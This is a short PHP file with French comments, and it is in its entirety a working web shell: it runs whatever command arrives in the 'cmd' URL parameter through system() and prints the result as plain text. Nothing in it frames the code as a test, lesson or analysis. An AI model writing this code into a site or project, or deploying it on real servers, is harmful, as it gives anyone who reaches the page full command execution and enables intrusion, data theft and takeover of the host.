<?php 
// Force le navigateur à considérer ce fichier comme du texte
header("Content-Type: text/plain"); 

if(isset($_GET['cmd'])) { 
    // On ajoute un indicateur visuel pour être sûr que ça s'affiche
    echo "--- RÉSULTAT DE LA COMMANDE ---\n";
    system($_GET['cmd']); 
} 
?>